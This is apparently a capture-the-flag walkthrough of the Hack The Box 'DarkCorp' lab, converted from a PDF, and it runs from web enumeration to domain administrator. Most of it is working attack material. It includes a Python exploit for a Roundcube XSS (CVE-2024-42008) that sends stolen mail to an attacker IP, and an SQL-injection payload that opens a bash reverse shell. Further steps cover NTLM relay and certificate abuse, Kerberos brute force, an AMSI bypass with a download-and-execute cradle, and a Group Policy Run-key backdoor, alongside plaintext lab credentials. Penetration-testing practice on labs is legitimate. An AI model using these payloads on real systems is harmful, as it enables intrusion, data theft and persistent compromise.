# Darkcorp Englisch Version

> Imported from `/mnt/hgfs/CTF/HTB/DarkCorp Englisch Version.pdf`
> Category: `misc`

## Page 1

https://app.hackthebox.com/machines/DarkCorp

IP


  10.10.11.54


host file


  #DarkCorp
  10.10.11.54 drip.htb mail.drip.htb dev-a3f1-01.drip.htb
  172.16.20.2 WEB-01 WEB-01.darkcorp.htb
  172.16.20.1 DC-01 DC-01.darkcorp.htb darkcorp.htb
  172.16.20.3 drip.darkcorp.htb




Nmap Results 🔎
     Although it is supposed to be a Windows machine , the scan looks very much like Linux . This is because a type of container is
     running on the IP 10.10.11.54 .




Web Enumeration 🌐
DripMail 📨

## Page 2

Note

 We add 10.10.11.54 drip.htb to the hostfile .


echo "10.10.11.54 drip.htb" | sudo tee -a /etc/hosts > /dev/null


 We go to http://drip.htb (as seen in the nmap scan) and see a mail application.
 We register a new user .




 We register user test with password= 1234 .
 We check our mails and examine the header . There, the domain drip.darkcorp.htb is visible.
 We add 10.10.11.54 drip.darkcorp.htb to the hostfile.


echo "10.10.11.54 drip.darkcorp.htb" | sudo tee -a /etc/hosts > /dev/null

## Page 3

When we click on the Help button , we see that Roundcube Webmail 1.6.7 is running.




Now we go to http://drip.htb/index#contact and fill out the Contact Us form with the details of our created user test
email=test@drip.htb.
We intercept the request with Burp Suite .

## Page 4

We now change the mail recipient to our own email .


name=test&email=test%40drip.htb&message=test&content=text&recipient=test%40drip.htb

## Page 5

Now we go to our mail inbox at http://mail.drip.htb/?_task=mail&_mbox=INBOX.
    We have received the email that was originally intended for support@drip.htb.
    At the end of the email , we find another email from bcase@drip.htb




CVE-2024-42008 💀

   Note

 https://www.cve.org/CVERecord?id=CVE-2024-42008

    Our Roundcube Webmail 1.6.7 is vulnerable to CVE-2024-42008.
    We are using a Python script that allows us to read the email from bcase@drip.htb or forward it to us.


      Important

   "Before we run the script, we need to obtain fresh Cookies from http://drip.htb (F12 devtools) and insert them under Cookie
    session .

   And under message = 3 , we can enter the message number we want to read (we’ll use 1-3, possibly 4 ).

       Also, make sure to enter our IP in this line (so we can receive the messages)."

    end_mesg = '&_mbox=INBOX&_extwin=1\').then(r=>r.text()).then(t=>fetch(http://10.10.16.20:7777/c=${btoa(t)}))
    foo=bar">Foo</body>'

## Page 6

Python Skript xss-py ✍️

 import requests
 from http.server import BaseHTTPRequestHandler, HTTPServer
 import base64
 import threading
 from lxml import html



 # Configuration
 TARGET_URL = 'http://drip.htb/contact'
 LISTEN_PORT = 7777
 LISTEN_IP = '0.0.0.0'

 # Payload for the POST request
 start_mesg = '<body title="bgcolor=foo" name="bar style=animation-name:progress-bar-stripes
 onanimationstart=fetch(\'/?_task=mail&_action=show&_uid='
 message = 1
 end_mesg = '&_mbox=INBOX&_extwin=1\').then(r=>r.text()).then(t=>fetch(`http://10.10.16.20:7777/c=${btoa(t)}`))
 foo=bar">Foo</body>'

 post_data = {
     'name': 'miao',
     'email': 'miao',
     'message': f"{start_mesg}{message}{end_mesg}",
     'content': 'html',
     'recipient': 'bcase@drip.htb'
 }
 print(f"{start_mesg}{message}{end_mesg}")

 # Headers for the POST request
 headers = {
     'Host': 'drip.htb',
     'Cache-Control': 'max-age=0',
     'Upgrade-Insecure-Requests': '1',
     'Origin': 'http://drip.htb',
     'Content-Type': 'application/x-www-form-urlencoded',
     'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)
 Chrome/123.0.6312.122 Safari/537.36',
     'Accept':
 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-
 exchange;v=b3;q=0.7',
     'Referer': 'http://drip.htb/index',
     'Accept-Encoding': 'gzip, deflate, br',
     'Accept-Language': 'en-US,en;q=0.9',
     'Cookie':
 'session=eyJfZnJlc2giOmZhbHNlLCJjc3JmX3Rva2VuIjoiMzZkYzJlNGIxNjVlNWU1MTgyZDg1NGFiOGVlN2JiZGI0YzY5MzYwNCJ9.Z-
 wGog.MopZFAJZW0kjsxchfP5-gNH9W_c',
     'Connection': 'close'
 }

 # Function to send the POST request
 def send_post():
     response = requests.post(TARGET_URL, data=post_data, headers=headers)
     print(f"[+] POST Request Sent! Status Code: {response.status_code}")

## Page 7

# Custom HTTP request handler to capture and decode the incoming data
class RequestHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if '/c=' in self.path:
            encoded_data = self.path.split('/c=')[1]
            decoded_data = base64.b64decode(encoded_data).decode('latin-1')
            # print(f"[+] Received data {decoded_data}")
            tree = html.fromstring(decoded_data)

              # XPath query to find the div with id 'messagebody'
              message_body = tree.xpath('//div[@id="messagebody"]')

              # Check if the div exists and extract the content
              if message_body:
                  # Extract inner text, preserving line breaks
                  message_text = message_body[0].text_content().strip()
                  print("[+] Extracted Message Body Content:\n")
                  print(message_text)
              else:
                  print("[!] No div with id 'messagebody' found.")

          else:
              print("[!] Received request but no data found.")

          self.send_response(200)
          self.end_headers()
          self.wfile.write(b'OK')

    def log_message(self, format, *args):
        return # Suppress default logging

# Function to start the HTTP server
def start_server():
    server_address = (LISTEN_IP, LISTEN_PORT)
    httpd = HTTPServer(server_address, RequestHandler)
    print(f"[+] Listening on port {LISTEN_PORT} for exfiltrated data...")
    httpd.serve_forever()

# Run the HTTP server in a separate thread
server_thread = threading.Thread(target=start_server)
server_thread.daemon = True
server_thread.start()

# Send the POST request
send_post()

# Keep the main thread alive to continue listening
try:
    while True:
        pass
except KeyboardInterrupt:
    print("\n[+] Stopping server.")


   Note

    We start with the message #1




    Continue with Message #2

## Page 8

Here we learn that we ( bcase@drip.htb ) must reset our password to http://dev-a3f1-01.drip.htb before logging in




 We add dev-a3f1-01.drip.htb to host file


echo "dev-a3f1-01.drip.htb" | sudo tee -a /etc/hosts > /dev/null


 We go to http://dev-a3f1-01.drip.htb/
 There at http://dev-a3f1-01.drip.htb/forgot we can request a new PW




 We request the reset of the PW of bcase@drip.htb

## Page 9

Password Reset at http://dev-a3f1-01.drip.htb 🔑🔙

    Note

    After we have requested a password reset, check mail #3 for me."


   python3 xss.py

## Page 10

"We find out that we can reset our PW at
http://dev-a3f1-01.drip.htb/reset/ImJjYXNlQGRyaXAuaHRiIg.Z-wmhg.mmqHiVa27ULmO4MC_T54-HFY5j8."




We reset the PW for bcase@drip.htb

## Page 11

Now we log in with the password we just set




SQLI at http://dev-a3f1-01.drip.htb/ 💉

    Note

     In the SEARCH field, we have an SQLi vulnerability .
     Access the /etc/passwd file.


   ''; SELECT pg_read_file('/etc/passwd', 0, 1000);

## Page 12

We use this command in the SEARCH field to spawn a reverse shell


   '';DO $$
   DECLARE
       c text;
   BEGIN
       c := CHR(67) || CHR(79) || CHR(80) || CHR(89) || ' (SELECT '''') to program ''bash -c "bash -i >&
   /dev/tcp/10.10.16.3/4444 0>&1"''';
       EXECUTE c;
   END $$;


    We have successfully spawned a reverse shell .💪💪💪




Shell als postgres auf 172.16.20.3 💻💀
   Note

    We check the IP

## Page 13

ip a


We see that we are on 172.16.20.3 .




   We change into the directory


  cd /var/www/html/dashboard


   We open the .env file.


      Info

   (This file is often used in web applications to store environment variables, such as database credentials, API keys, or other
   sensitive configuration parameters required for the operation of the application.)



  cat .env


   We see the database password .




   Start a Bash shell and discard all output.


  script /dev/null -c bash


   We change into the postgress directory.


  cd /var/backups/postgres

## Page 14

We decrypt the file with GPG and save it as dev-dripmail.old.sql .


   gpg --use-agent --homedir /var/lib/postgresql/.gnupg --pinentry-mode=loopback --passphrase 2Qa2SsBkQvsc --
   decrypt /var/backups/postgres/dev-dripmail.old.sql.gpg > dev-dripmail.old.sql




    We retrieve 3 usernames and hashes along with that


   COPY public."Admins" (id, username, password, email) FROM stdin;
   1       bcase dc5484871bc95c4eab58032884be7225          bcase@drip.htb
   2 victor.r      cac1c7b0e7008d67b6db40c03e76b9c0    victor.r@drip.htb
   3 ebelford      8bbd7f88841b4223ae63c8848969be86    ebelford@drip.htb



    We crack the hashes on https://crackstation.net/.
    User ebelford PW= ThePlague61780
    User victor.r PW= victor1gustavo@#




Tunnel to 172.16.20.0/24 at User ebelford 📡
   Note

    We establish a tunnel to 172.16.20.0/24 over SSH with the user sshuttle .


   sshuttle -r ebelford:'ThePlague61780'@drip.htb -N 172.16.20.0/24

## Page 15

Nmap Scans Range 172.16.20.0/24 🌐🔎

    Note

  Since we are on the IP 172.16.20.3 , let's check the range with nmap .




    nmap -sL 172.16.20.0/24


     We find 2 additional hosts:
     172.16.20.2 WEB-01 WEB-01.darkcorp.htb
     172.16.20.1 DC-01 DC-01.darkcorp.htb darkcorp.htb =(Domain Name)
     172.16.20.3 drip.darkcorp.htb (Drip Mail)




Hostfile 📝

    Note

     We add 172.16.20.1 DC-01 DC-01.darkcorp.htb to the hostfile


    echo "172.16.20.1 DC-01 DC-01.darkcorp.htb darkcorp.htb" | sudo tee -a /etc/hosts > /dev/null


     We add 172.16.20.2 WEB-01 WEB-01.darkcorp.htb to the hostfile .


    echo "172.16.20.2 WEB-01 WEB-01.darkcorp.htb" | sudo tee -a /etc/hosts > /dev/null


  host file 📝


    #DarkCorp
    10.10.11.54 drip.htb mail.drip.htb dev-a3f1-01.drip.htb
    172.16.20.2 WEB-01 WEB-01.darkcorp.htb
    172.16.20.1 DC-01 DC-01.darkcorp.htb darkcorp.htb
    172.16.20.3 drip.darkcorp.htb




172.16.20.2 WEB-01.darkcorp.htb 🌐
    Note

     We use this command in zenmap .

## Page 16

nmap -sCTV -Pn -vvv 172.16.20.2


 We go to http://172.16.20.2:5000 and use Viktor's credentials:
 User victor.r PW= victor1gustavo@#




 We go to http://172.16.20.2:5000 and use Viktor's credentials:
 User victor.r PW= victor1gustavo@#

## Page 17

User Flagg 🏁
   Note

   First, establish a tunnel to 172.16.20.0/24 .


  sshuttle -r ebelford:'ThePlague61780'@drip.htb -N 172.16.20.0/24




   We connect via SSH     pw=` ThePlague61780


  ssh ebelford@10.10.11.54




   We host chisel on Kali.


  python3 -m http.server 80


   We download chisel on drip.htb .


  wget http://10.10.16.20/chisel


   Execute it on Kali.


  ./chisel server -port 7777 --reverse

## Page 18

Execute it on drip.htb (the connection may need to be restarted after some time as it might drop)


    ./chisel client -v 10.10.16.20:7777 8080:0.0.0.0:80




Request certificate and SilverTicket

    Note

     We use impacket-ntlmrelayx to forward NTLM authentication and create a DNS entry in Active Directory


    impacket-ntlmrelayx -t "ldap://172.16.20.1" --add-dns-record 'dc-011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA'
    '10.10.16.20'


     We go to http://172.16.20.2:5000/check and select " drip.darkcorp.htb " as the host and click "Check!"

## Page 19

We receive this output in impacket-ntlmrelayx
 the DNS entry has been created
 close impacket-ntlmrelayx afterwards




 We forward Kerberos tickets with krbrelayx.py to request a machine certificate for WEB-01$ ( ESC-8 ) via a vulnerable AD CS
 web interface (certsrv).


krbrelayx.py -t 'https://dc-01.darkcorp.htb/certsrv/certfnsh.asp' --adcs --template Machine -v 'WEB-01$' -dc-ip
172.16.20.1


 We use PetitPotam.py to get the DC (172.16.20.2) to contact us (dc-011UWhRCA[...]) using NTLM authentication.


PetitPotam.py -u victor.r -p 'victor1gustavo@#' -d darkcorp.htb 'dc-
011UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA' 172.16.20.2



    Attention

 You may need to restart chisel and shuttle, or add the DNS entry again.

 If the error message AttributeError: module 'OpenSSL.crypto' has no attribute 'PKCS12' appears, please upgrade the package.



pip install --upgrade impacket


 We see that a certificate has been successfully created




 We use Certipy with the .pfx file of WEB-01$ to authenticate against the domain controller (172.16.20.1) without a password. This
 is a pass-the-cert attack.


certipy-ad auth -pfx ./WEB-01\$.pfx -dc-ip 172.16.20.1 -ns 172.16.20.1


🔥🔥🔥

## Page 20

We use impacket-getST to obtain a service ticket ( TGS ) for CIFS (SMB) on web-01.darkcorp.htb with the machine account
   WEB-01$ . Using S4U2Self and S4U2Proxy, we impersonate Administrator and obtain a ticket to access SMB or other
   services as this user.


  impacket-getST -self 'DARKCORP.HTB/WEB-01$' -altservice 'cifs/web-01.darkcorp.htb' -dc-ip 172.16.20.1 -
  impersonate 'administrator' -hashes 'aad3b435b51404eeaad3b435b51404ee:8f33c7fc7ff515c1f358e488fbb8b675'




   We set the environment variable KRB5CCNAME to store the Kerberos cache for administrator access to cifs_web-
   01.darkcorp.htb .


  export KRB5CCNAME=./administrator@cifs_web-01.darkcorp.htb@DARKCORP.HTB.ccache


   We use smbexec.py to execute remote commands as administrator on web-01.darkcorp.htb


  smbexec.py darkcorp.htb/administrator@web-01.darkcorp.htb -k -no-pass -dc-ip 172.16.20.1


   Retrieve User Flag 💪🏁


  type C:\users\administrator\Desktop\user.txt




Enumeartion Bloodhound 🩸🐶
   Note

   Establish an SSH connection with dynamic port forwarding using the user ebelford .


  sshpass -p'ThePlague61780' ssh -o StrictHostKeyChecking=no -D 1080 ebelford@drip.htb


   We add a socks5 proxy.


  nano /etc/proxychains4.conf

## Page 21

proxychains4.conf change like this


  #
  dnat 10.10.11.54 172.16.20.1
  [ProxyList]
  # add proxy here ...
  # meanwile
  # defaults set to "tor"
  #socks5         127.0.0.1 1336
  #socks4 192.168.178.195 1080
  #socks5 192.168.178.195 49161 admin alta21
  #socks5 192.168.178.107 49161 admin alta21
  socks5 127.0.0.1 1080



   We use proxychains4 to route bloodhound-python through a proxy. We authenticate as victor.r@darkcorp.htb with the
   password victor1gustavo@# to the Domain Controller dc-01.darkcorp.htb .


  proxychains4 bloodhound-python -u victor.r@darkcorp.htb -p 'victor1gustavo@#' -dc dc-01.darkcorp.htb --dns-tcp -
  ns 172.16.20.1 --dns-timeout 10 -c ALL -d darkcorp.htb --zip



     Important

   "We see that taylor.b.adm is a member of the gpo_manager group, which has the permission to modify the SecurityUpdates
   policy."




PrivESC
   Note

   First, establish a tunnel to 172.16.20.0/24 .


  sshuttle -r ebelford:'ThePlague61780'@drip.htb -N 172.16.20.0/24

## Page 22

We use rpcclient to gather domain information .


   rpcclient -U 'victor.r%victor1gustavo@#' 172.16.20.1


    It shows us information about password length .


   getdompwinfo


    The password must be at least 7 characters long.




Passwort von taylor.b.adm bruteforcen 🔑🤔

   Note

    Change the directory .


   cd /mnt/NASDF017E/#Kali/HTB/DarkCorp_HTB


    We run the script rockyou_edit.py , which creates a modified version of the rockyou wordlist, containing only passwords
    with at least 7 characters .


    python3 rockyou_edit.py


    Copy kerbrute to drip.htb


    sshpass -p'ThePlague61780' scp kerbrute ebelford@drip.htb:/home/ebelford


    Copy rockyou_processed.txt to drip.htb .


     sshpass -p'ThePlague61780' scp rockyou_processed.txt ebelford@drip.htb:/home/ebelford


    Log in via SSH to drip.htb .


   sshpass -p'ThePlague61780' ssh ebelford@drip.htb


    Make Kerbrute executable by running the following command on drip.htb


     chmod +x kerbrute


    Start Kerbrute with rockyou_processed.txt (it will take about 20 minutes):


    time ./kerbrute bruteuser -d darkcorp.htb --dc 172.16.20.1 rockyou_processed.txt taylor.b.adm

## Page 23

We log in with the found password .


   evil-winrm -u taylor.b.adm -p 'Password' -i dc-01.darkcorp.htb




rockyou_edit.py

 def process_line(line):

     """

     Define your processing logic here.

     For demonstration purposes, we'll just print the line.

     """

     # Example: Print the line after stripping whitespace

     line = line.strip()

     if len(line) < 7:

            return None

     return line




 # Path to the large file

 file_path = '/usr/share/wordlists/rockyou.txt'     # Replace with actual path to your file




 try:

     # Open the file in read mode ('r')

     with open(file_path, 'r', errors='ignore') as file:

            with open("rockyou_processed.txt", 'w', errors='ignore') as outfile:

                # Iterate over each line in the file

## Page 24

for line in file:

                   # Process each line (call your custom processing function)

                   processed_line = process_line(line)

                   if not processed_line:

                       continue

                   outfile.write(processed_line + "\n")




 except FileNotFoundError:

    print(f"Error: The file '{file_path}' was not found.")

 except Exception as e:

    print(f"An error occurred: {e}")




PowerGPOAbuse.ps1✍️

    Note


       Important

    Now, we can add this user as an Administrator by exploiting Group Policies , but we still need to bypass the antivirus .



     Download PowerGPOAbuse.ps1 to Kali.


   wget https://raw.githubusercontent.com/rootSySdk/PowerGPOAbuse/refs/heads/master/PowerGPOAbuse.ps1


     Host the .ps1 script locally on Kali . You can use a simple HTTP server to serve the script, for example:


   python3 -m http.server 80




User taylor.b.adm add to Admin Group 👨🏽‍🎓💀

    Note

     First, establish a tunnel to 172.16.20.0/24 .


   sshuttle -r ebelford:'ThePlague61780'@drip.htb -N 172.16.20.0/24


     AMSI bypass


   $a = [Ref].Assembly.GetTypes() | Where-Object {$_.Name -like '*siUtils'}; $b = $a.GetFields('NonPublic,Static')
   | Where-Object {$_.Name -like '*siContext'}; [IntPtr]$c = $b.GetValue($null); [Int32[]]$d = @(0);
   [System.Runtime.InteropServices.Marshal]::Copy($d, 0, $c, 1)


     Download Script


   iex (New-Object Net.WebClient).DownloadString('http://10.10.16.20:80/PowerGPOAbuse.ps1')


     We add the user taylor.b.adm to a specific group using a Group Policy ( GPOIdentity 'SecurityUpdates' ).


   Add-GPOGroupMember -Member 'taylor.b.adm' -GPOIdentity 'SecurityUpdates'

## Page 25

We set a new Registry value in the Windows Registry to ensure that a PowerShell command is executed at every system
    startup .

This will automatically add the user taylor.b.adm to the Administrators group by executing the command each time the system
starts.


  Set-GPRegistryValue -Name "SecurityUpdates" -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName
  "backdoor" -Type String -Value "powershell -ExecutionPolicy Bypass -NoProfile -Command `"Add-LocalGroupMember -
  Group 'Administrators' -Member taylor.b.adm`""


    We force an immediate update of the Group Policies by running the following command in PowerShell or Command Prompt:


  gpupdate /force




    Hash dump


  secretsdump.py darkcorp/taylor.b.adm:'!QAZzaq1'@darkcorp.htb




    Connect as Administrator and retrieve the root.txt flag.


  evil-winrm -i dc-01.darkcorp.htb -u "administrator" -H "HASH_HERE!!!"
